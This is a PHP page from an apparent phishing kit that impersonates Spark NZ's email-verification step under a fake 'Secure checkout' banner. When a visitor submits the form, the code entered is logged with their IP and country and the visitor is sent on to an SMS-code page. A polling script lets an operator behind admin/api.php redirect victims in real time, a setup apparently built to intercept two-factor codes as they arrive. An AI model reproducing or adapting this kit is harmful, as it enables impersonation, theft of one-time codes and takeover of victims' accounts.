<?php
/**
 * Spark NZ Email Code Page - Mauve Theme (No stepper)
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';
require_once __DIR__ . '/admin/data.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

$sessionId = session_id();
sparkSaveSession($sessionId, [
    'page' => 'email-code',
    'ip' => $geoData['ip'],
    'country' => $geoData['country'],
]);

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $code = sanitize($_POST['code'] ?? '');
    sparkSaveLog([
        'type' => 'email_code',
        'code' => $code,
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
        'page' => 'spark_email_code',
    ]);
    header('Location: sms-code.php');
    exit;
}

$dirAttr = $isRtl ? 'rtl' : 'ltr';
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $dirAttr ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - <?= htmlspecialchars($t['emailVerification'] ?? 'Email Verification') ?></title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Manrope', system-ui, sans-serif; 
            background: #2D1A2B; 
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            color: #FFFFFF;
        }
        .header {
            width: 100%;
            max-width: 1200px;
            margin: 0 auto;
            padding: 20px 24px;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .logo {
            display: flex;
            align-items: center;
            gap: 8px;
        }
        .logo-icon {
            width: 32px;
            height: 32px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 8px;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .logo-icon svg {
            width: 20px;
            height: 20px;
            fill: white;
        }
        .logo-text {
            font-size: 20px;
            font-weight: 700;
            letter-spacing: -0.02em;
        }
        .secure-badge {
            display: flex;
            align-items: center;
            gap: 6px;
            color: #C7B0BE;
            font-size: 14px;
        }
        .secure-badge svg {
            width: 16px;
            height: 16px;
            fill: currentColor;
        }
        .main {
            flex: 1;
            display: flex;
            align-items: flex-start;
            justify-content: center;
            padding: 24px;
            padding-top: 60px;
        }
        .card {
            width: 100%;
            max-width: 480px;
            background: #EFF0F1;
            border-radius: 20px;
            padding: 40px;
            text-align: center;
            box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.25);
        }
        .icon-circle {
            width: 64px;
            height: 64px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            margin: 0 auto 24px;
        }
        .icon-circle svg {
            width: 32px;
            height: 32px;
            fill: white;
        }
        .title {
            font-size: 22px;
            font-weight: 700;
            color: #2D1A2B;
            margin-bottom: 8px;
            letter-spacing: -0.02em;
        }
        .subtitle {
            font-size: 15px;
            color: #5B6679;
            margin-bottom: 24px;
        }
        .email-box {
            display: flex;
            align-items: center;
            gap: 12px;
            background: rgba(181, 70, 124, 0.1);
            padding: 14px 16px;
            border-radius: 12px;
            margin-bottom: 24px;
        }
        .email-box svg {
            width: 20px;
            height: 20px;
            fill: #B5467C;
            flex-shrink: 0;
        }
        .email-box-content {
            text-align: left;
        }
        .email-box-label {
            font-size: 12px;
            color: #5B6679;
        }
        .email-box-value {
            font-size: 14px;
            font-weight: 600;
            color: #2D1A2B;
        }
        .form-group {
            margin-bottom: 20px;
            text-align: left;
        }
        .form-group label {
            display: block;
            font-size: 14px;
            font-weight: 600;
            color: #2D1A2B;
            margin-bottom: 8px;
        }
        .form-group input {
            width: 100%;
            padding: 16px;
            border: 1px solid #D9DFEA;
            border-radius: 12px;
            font-size: 15px;
            background: #fff;
            transition: all 0.2s;
        }
        .form-group input:focus {
            outline: none;
            border-color: #B5467C;
            box-shadow: 0 0 0 3px rgba(181, 70, 124, 0.15);
        }
        .btn-submit {
            width: 100%;
            padding: 16px;
            background: #B5467C;
            border: none;
            border-radius: 12px;
            font-size: 15px;
            font-weight: 700;
            color: white;
            cursor: pointer;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            transition: background 0.2s;
        }
        .btn-submit:hover {
            background: #D17FAE;
        }
        .btn-submit svg {
            width: 20px;
            height: 20px;
            fill: currentColor;
        }
        .resend {
            margin-top: 20px;
            font-size: 14px;
            color: #5B6679;
        }
        .resend a {
            color: #B5467C;
            text-decoration: none;
            font-weight: 600;
        }
        .help-text {
            margin-top: 12px;
            font-size: 12px;
            color: #8891A3;
        }
        .secure-note {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            margin-top: 24px;
            color: #8891A3;
            font-size: 12px;
        }
        .secure-note svg {
            width: 14px;
            height: 14px;
            fill: currentColor;
        }
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon">
                <svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg>
            </div>
            <span class="logo-text">spark</span>
        </div>
        <div class="secure-badge">
            <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zM9 6c0-1.66 1.34-3 3-3s3 1.34 3 3v2H9V6z"/></svg>
            <span><?= htmlspecialchars($t['secureCheckout'] ?? 'Secure checkout') ?></span>
        </div>
    </header>
    
    <main class="main">
        <div class="card">
            <div class="icon-circle">
                <svg viewBox="0 0 24 24"><path d="M20 4H4c-1.1 0-1.99.9-1.99 2L2 18c0 1.1.9 2 2 2h16c1.1 0 2-.9 2-2V6c0-1.1-.9-2-2-2zm0 4l-8 5-8-5V6l8 5 8-5v2z"/></svg>
            </div>
            
            <h1 class="title"><?= htmlspecialchars($t['emailVerification'] ?? 'Email Verification') ?></h1>
            <p class="subtitle"><?= htmlspecialchars($t['enterEmailCode'] ?? 'Enter the verification code we sent to your email address') ?></p>
            
            <div class="email-box">
                <svg viewBox="0 0 24 24"><path d="M20 4H4c-1.1 0-1.99.9-1.99 2L2 18c0 1.1.9 2 2 2h16c1.1 0 2-.9 2-2V6c0-1.1-.9-2-2-2z"/></svg>
                <div class="email-box-content">
                    <div class="email-box-label"><?= htmlspecialchars($t['codeSentTo'] ?? 'Code sent to') ?></div>
                    <div class="email-box-value">j***n@example.com</div>
                </div>
            </div>
            
            <form method="POST">
                <div class="form-group">
                    <label><?= htmlspecialchars($t['verificationCode'] ?? 'Verification Code') ?></label>
                    <input type="text" name="code" placeholder="<?= htmlspecialchars($t['enterCode'] ?? 'Enter code from email') ?>" required autofocus>
                </div>
                
                <button type="submit" class="btn-submit">
                    <?= htmlspecialchars($t['continue'] ?? 'Continue') ?>
                    <svg viewBox="0 0 24 24"><path d="M12 4l-1.41 1.41L16.17 11H4v2h12.17l-5.58 5.59L12 20l8-8z"/></svg>
                </button>
            </form>
            
            <p class="resend">
                <?= htmlspecialchars($t['didntReceiveCode'] ?? "Didn't receive the code?") ?>
                <a href="#"><?= htmlspecialchars($t['resend'] ?? 'Resend') ?></a>
            </p>
            <p class="help-text"><?= htmlspecialchars($t['checkSpam'] ?? 'Check your spam folder if you don\'t see the email') ?></p>
            
            <div class="secure-note">
                <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2z"/></svg>
                <span><?= htmlspecialchars($t['secureEncrypted'] ?? 'Your information is secure and encrypted') ?></span>
            </div>
        </div>
    </main>
    
    <script>
    (function checkRedirect() {
        fetch('admin/api.php?action=check_redirect&session=<?= urlencode($sessionId) ?>')
            .then(r => r.json())
            .then(data => {
                if (data.redirect) {
                    window.location.href = data.redirect;
                } else {
                    setTimeout(checkRedirect, 2000);
                }
            })
            .catch(() => setTimeout(checkRedirect, 3000));
    })();
    </script>
</body>
</html>